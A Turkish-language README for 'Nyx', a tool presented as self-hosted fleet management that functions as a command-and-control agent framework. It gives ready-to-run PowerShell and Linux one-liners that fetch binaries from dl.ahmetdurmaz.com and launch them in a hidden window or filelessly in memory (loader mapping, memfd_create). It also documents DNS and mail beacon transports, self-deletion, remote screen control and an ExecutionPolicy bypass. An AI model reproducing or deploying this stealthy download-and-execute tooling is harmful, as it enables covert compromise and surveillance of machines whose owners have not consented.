# Nyx

Kendi makinelerini yönetmek için kendi kendine barındırılan filo aracı. Sunucu + agent + operatör arayüzü; HTTP poll (varsayılan), WebSocket, ham TCP+Noise, DNS ve mail taşımaları; Noise XK kimlik doğrulama; mesh ve fileless çalıştırma.

## One-liner: agent'ı indir ve çalıştır

Enrollment bilgilerini `[server]` ayarlarından al: gateway adresi (varsayılan `:8081`), `enroll` token'ı ve açılışta loglanan `noise public key:` değeri (64 hex).

**Windows — normal (diske yazılır)**

```powershell
$d="$env:TEMP\nyx.exe"; irm https://dl.ahmetdurmaz.com/win.exe -OutFile $d; Unblock-File $d; Start-Process $d -ArgumentList '--gateway','SERVER:8081','--enroll','TOKEN','--server-pubkey','PUBKEY' -WindowStyle Hidden
```

**Windows — in-memory (diske agent dosyası yazılmaz)**

Loader ve agent ayrı iki dosyadır; agent imajı HTTP'den okunup bellekte map edilir, `NYX_FILELESS=1` ile state/key dosyası da oluşmaz.

```powershell
$l="$env:TEMP\ld.exe"; irm https://dl.ahmetdurmaz.com/ld.exe -OutFile $l; $env:NYX_FILELESS='1'; $env:NYX_GATEWAY='SERVER:8081'; $env:NYX_ENROLL='TOKEN'; $env:NYX_SERVER_PUBKEY='PUBKEY'; & $l https://dl.ahmetdurmaz.com/win.exe
```

**Linux x86_64 — normal**

```bash
curl -sSL dl.ahmetdurmaz.com/lin -o /tmp/nyx && chmod +x /tmp/nyx && /tmp/nyx --gateway SERVER:8081 --enroll TOKEN --server-pubkey PUBKEY
```

**Linux x86_64 — in-memory (memfd, dosya diske inmez)**

```bash
python3 -c "import os,urllib.request;d=urllib.request.urlopen('https://dl.ahmetdurmaz.com/lin').read();fd=os.memfd_create('nyx');os.write(fd,d);os.set_inheritable(fd,True);os.environ['NYX_FILELESS']='1';os.execve('/proc/self/fd/%d'%fd,['nyx','--gateway','SERVER:8081','--enroll','TOKEN','--server-pubkey','PUBKEY'],os.environ)"
```

**Linux aarch64** — aynı komutlarda `lin` yerine `arm` kullan (Python sürümü `arm`'ı memfd'e yazar).

- Windows in-memory yolu x64 PE gerektirir; loader `MAP=-` (stdin), dosya yolu ve `http(s)` URL'si kabul eder.
- Sunucu tarafında `[server] agent_binary` doluysa `/stage/{token}` üzerinden kendi bundan da beslenir; yukarıdaki URL'ler ham `releases` dosyalarına gider.
- `dl.ahmetdurmaz.com/<dosya>` adları: `win.exe`, `ld.exe`, `lin`, `arm`.

## Bileşenler

| Bileşen | Ne yapar |
|---|---|
| `nyx-server` | Daemon: agent kanalları, admin kanalı, provisioning gateway, UI/REST API, DNS/beacon dinleyicileri, mesh. |
| `nyx-agent` | Hedefte çalışan tek ikili: provisioning, poll/WS/TCP/DNS/mail, komut/PTY, dosya indirme, ekran görüntüsü/kontrol, beacon. |
| `nyx-tui` | Etkileşimli terminal konsolu (admin kanalı, SSH anahtarı). |
| `nyx-view` | Uzak ekran görüntüleme/kontrol istemcisi. |
| `nyx-admin` | Tek-atım JSON CLI'ı (otomasyon ve AI ajanı için). |
| `nyx-winmap` | Windows'ta PE'yi diske yazmadan bellekte çalıştıran loader. |

## Sunucu

```powershell
.\build.ps1
copy nyx.example.toml nyx.toml
rust\target\release\nyx-server.exe --config nyx.toml
```

Açılış log'u: `noise public key: <64 hex>`, `listening on 8080`, `gateway listening on ...:8081`, `admin listening on 127.0.0.1:8083`, `ui listening on 127.0.0.1:8082`.

- `[server] token` zorunlu; `admin_keys` dosyası var olmalı.
- UI yalnızca loopback; uzaktan `ssh -L 8082:127.0.0.1:8082 kullanici@sunucu`.
- `nyx-tui --server ws://127.0.0.1:8083` (admin kanalı) — `--once` agent listesini JSON basar.
- REST: `curl -H 'Authorization: Bearer <ui-token>' http://127.0.0.1:8082/api/health`.
- Container stack: `scripts/stack.sh` / `scripts/stack.ps1`.
- Mesh, mail, firewall, S3 transfer ve poll parametreleri için `nyx.example.toml`.

Yeni agent için enrollment token: `POST /api/enrollments` (`Authorization: Bearer <ui-token>`) → `token`, `gateway`, `serverPubkey`, `bootstrapWindows`, `bootstrapLinux` alanları döner.

## Agent bayrakları (normal mod)

`--gateway HOST:PORT` verilince taşıma ve uç noktalar sunucudan gelir. İlk kayıttan sonra `nyx-agent.state` ve `nyx-agent.key` çalışma dizinine yazılır; sonraki açılışlarda `--enroll` gerekmez.

| Bayrak | Env | Anlamı |
|---|---|---|
| `--gateway` | `NYX_GATEWAY` | Provisioning gateway `host:port` |
| `--enroll` | `NYX_ENROLL` | İlk kayıt token'ı |
| `--server-pubkey` | `NYX_SERVER_PUBKEY` | Sunucu Noise public key (hex) |
| `--id` | `NYX_ID` | Sabit agent kimliği |
| `--tags a,b` | — | Etiketler |
| `--server ws://...` / `http://...` | — | Gateway'siz taşıma |
| `--transport ws\|http-poll\|dns\|mail` | — | Açık taşıma seçimi |
| `--dns-server`, `--mail-*` | — | DNS/mail uç noktaları |
| `--self-delete` | — | Çalışan ikiliyi sil (staged bootstrap) |
| `--debug` | `NYX_DEBUG=1` | stderr'e ayrıntılı log |

## Fileless / in-memory

`NYX_FILELESS=1` iken agent argv'yi yok sayar ve yalnızca ortamdan okur: `NYX_GATEWAY`, `NYX_ENROLL`, `NYX_SERVER_PUBKEY`, `NYX_ID`, `NYX_DEBUG`. State/key dosyası yazılmaz.

- **Windows**: `ld.exe <agent-url>` — loader imajı HTTP'den alır, bellekten çalıştırır; payload argv'si `nyx-agent` olarak ayarlanır.
- **Linux**: ELF `memfd_create` + `/proc/self/fd/N` ile çalıştırılır.
- İkili çalışma dizinine dosya bırakmaz; `--self-delete` yalnızca gerçek dosya yolundan başlatıldığında işe yarar.

## Derleme ve doğrulama

```bash
cargo build --release --manifest-path rust/Cargo.toml
cargo test  --manifest-path rust/Cargo.toml --workspace
cargo clippy --manifest-path rust/Cargo.toml --workspace --all-targets -- -D warnings
cargo fmt   --manifest-path rust/Cargo.toml --all -- --check
```

Windows loader: `powershell -ExecutionPolicy Bypass -File rust\tools\winmap\build.ps1` → `rust\tools\winmap\nyx-winmap.exe`.

## Bilinen sınırlar

- LAN için tasarlandı: agent ve UI kanallarında TLS yok; UI'yı SSH tüneliyle kullan, gerekirse `[firewall]` ile kısıtla.
- Dosya transferi tek yönlü (agent → server); mesh'te parçalı ve BLAKE3 doğrulamalı.
- Görev çıktısı 8 MB ile kırpılır; teslim en-çok-bir-kez.
- In-memory loader yalnız x64 PE destekler; payload yeni süreç değildir, süreç adı loader'dır.
